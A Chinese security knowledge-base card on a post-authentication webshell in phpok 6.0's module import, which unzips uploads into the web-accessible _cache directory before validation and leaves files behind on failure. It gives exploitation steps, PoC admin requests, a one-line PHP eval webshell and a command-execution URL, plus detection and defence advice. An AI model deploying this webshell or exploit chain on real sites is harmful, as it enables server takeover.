---
id: web-generic-file-upload-import-extract-before-validate-cache-webshell
title: 模块导入先解压后校验：导入失败仍把 PHP 木马留在 Web 可访问的 _cache 目录
type: scenario
domain: web
path: web/generic/file-upload
technique: import-unzip-before-validate-cache-leftover-webshell
aliases:
- 先解压后校验
- 导入失败残留 webshell
- _cache 目录 getshell
- 模块导入 getshell
- phpok 模块导入漏洞
- 解压先于校验
tags:
- web
- php
- file-upload
- zip
- unzip
- cache
- webshell
- rce
- post-auth
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V835
  verified_at: '2026-11-16T00:11:07+08:00'
  notes: 已对照 content.md 全文与 13 张图核对：module_control.php::import_f 先 phpzip->unzip 到 dir_cache 再检查 module.xml、失败仅报错不清理（原文代码块）；上传请求 c=upload&f=zip 与导入请求 c=module&f=import&zipfile=_cache/0eb054f91b4f2a92.zip（图10-13）；_cache/wdnmd 残留 module.xml 与 shell.php，访问 _cache/wdnmd/shell.php?h3=system('whoami') 回显 h3rmesk1t\95235（图11）。已修正 PoC 说明中「原文参数有打码」的错误表述（原文为完整测试请求）。dedup 相邻候选（info.php 安装器 0.909、迅睿联动导入、EMLOG、极致CMS）均非「先解压后校验、失败残留」失败路径模式，新场景成立。skip 核对：插件中心/程序升级 zip 上传解压与既有后台 ZIP 上传解压卡同链，不立卡可接受。CNVD-2021-51869~51872 仅截图展示、原文未给 CVE 与受影响版本区间，未设 affected_versions。未验证点：未对 phpok6 实际部署复现。
---

## 一句话结论

当后台「模块/插件导入」功能先把上传的 ZIP 解压到 `_cache` 等工作目录、之后才检查包内 `module.xml` 等标记文件时，即使校验失败、界面提示「导入失败」，解压出来的 PHP 文件仍会留在 `_cache` 下；只要该缓存目录能被 Web 访问且未被清理，攻击者带上管理员会话上传含木马的 ZIP，再触发一次导入，就能访问 `_cache/<目录>/shell.php` 执行任意 PHP（原文 phpok6.0 实测 `system(whoami)` 成功）。

## 原理

- **校验顺序错误**：模块导入的常见实现是「上传 ZIP → 解压到临时/缓存目录 → 检查 `module.xml`/`info.php` → 校验通过才安装」。如果 `unzip()` 在校验之前执行，校验失败只是抛错返回，并不会删除已经解压的文件。
- **错误路径未清理**：原文 `module_control.php::import_f()` 先 `phpzip->unzip($this->dir_root.$zipfile, $this->dir_cache)`，再检查 `$this->dir_cache.'module.xml'`；不存在时只 `error('导入模块失败，请检查解压缩是否成功')`，`_cache` 中的解压结果保留。
- **缓存目录在 Web 根下**：phpok 的 `_cache` 位于站点目录内，若 Web 服务器对该目录可读/可解析 PHP，且后台没有「清空缓存」或目录访问限制，攻击者可直接请求解压出的 PHP 文件。
- **文件名与路径保持原样**：解压不会改名，ZIP 内的 `wdnmd/shell.php` 会落到 `_cache/wdnmd/shell.php`，访问路径可预测。
- **与「插件安装器只校验 info.php」的区别**：那条是「校验通过后整包解压到 templates/modules」；本条是「先解压、再校验，失败也残留」，利用的是失败路径与可访问缓存目录，触发条件不同。
- **前提**：需要管理员后台权限；但很多 CMS 只把前台做安全，后台功能（模块导入/升级/备份恢复）常是薄弱点。

## 触发条件

- 已取得 CMS 管理员会话，能访问模块导入/插件安装等上传 ZIP 的功能。
- 导入实现先解压后校验，失败路径不删除解压文件。
- 解压目标目录（如 `_cache`）位于 Web 根下且可被浏览器访问，Web 服务器会解析其中的 `.php`。
- 缓存目录未被自动清理，或清理周期足够长。

## 利用步骤

1. 从后台导出一个已有模块，得到只含 `module.xml` 等文件的 ZIP。
2. 在 ZIP 内新增一个 PHP 文件（如 `wdnmd/shell.php`），内容为 `<?php phpinfo(); @eval($_GET['h3']); ?>`，重新打包。
3. 通过模块导入的上传接口上传该 ZIP；抓包可见上传请求与 `_cache/<hash>.zip` 的路径。
4. 提交导入请求，例如 `c=module&f=import&zipfile=_cache/<hash>.zip`；页面提示「导入模块失败，请检查解压缩是否成功」。
5. 直接访问 `/_cache/<压缩包内目录>/shell.php?h3=system(whoami)`，若能执行命令即 getshell。
6. 若 `_cache` 有目录访问限制，可结合目录枚举/猜测压缩包内目录名；或改用插件中心/程序升级等其他解压点。

## PoC

```text
# 1) 导出模块 zip，加入 shell.php 后重新打包
# 2) 上传（phpok 示例）
/phpok6/admin.php?c=upload&f=zip&PHPSESSION=<sid>&id=WU_FILE_0&name=wdnmd.zip&type=application/x-zip-compressed

# 3) 触发导入，zipfile 指向 _cache 下的压缩包
/phpok6/admin.php?c=module&f=import&zipfile=_cache/<hash>.zip

# 页面返回：导入模块失败，请检查解压缩是否成功
# 4) _cache/wdnmd/ 下已残留 module.xml 与 shell.php
http://target/phpok6/_cache/wdnmd/shell.php?h3=system(whoami)
```

说明：原文请求示例中的 PHPSESSION 与 `_cache/<hash>.zip` 均为测试环境实际值，利用时以响应为准；phpok 6.0 为实验环境版本，非受影响区间。

## 变体与关联

- 关联：`[[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]`（安装器只校验 info.php 后整包解压到 Web 目录）、`[[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]`（上传与任意解压两个端点组合）、`[[web-generic-file-upload-ipa-autounzip-jsp-webshell]]`（自动解压落 JSP）、`[[code-analysis-vuln-discovery-default-insecure-archive-extract-api]]`（解压 API 的 Zip Slip 审计）。
- 同文章其他解压点：插件中心 `upload&f=zip`、程序升级 `update&f=zip` 的 ZIP 上传与解压同样只校验扩展名/大小、不检查包内内容，可整包解压到 Web 目录直接 getshell；这些与前两张「后台 ZIP 上传解压」卡同链，未单独成卡。
- 变体：备份恢复、语言包导入、主题导入等任何「先解压后校验」的功能；校验失败后残留的目录也可能在 `runtime`、`temp`、`uploads` 等可访问路径。
- 边界：后台强制清理缓存、`_cache` 禁止 Web 访问、仅允许白名单内的模块包、解压前先校验签名/文件清单时失效。

## 检测与防御

- 代码层：先校验（文件清单、`module.xml`/`info.php`、扩展名白名单、路径穿越）再解压；解压到 Web 根之外的临时目录；校验失败时删除临时目录。
- 部署层：禁止 Web 访问 `_cache`/`runtime`/`temp` 等目录（Nginx/Apache 规则），或把缓存目录移出 Web 根；定期清理缓存。
- 监控：后台模块导入/上传请求与 `_cache` 下新增 `.php` 文件；Web 访问日志中出现对 `_cache/*.php` 的请求。
- 加固：管理员强口令与 2FA、限制后台入口；文件完整性监控；禁用不必要的模块导入/升级功能。
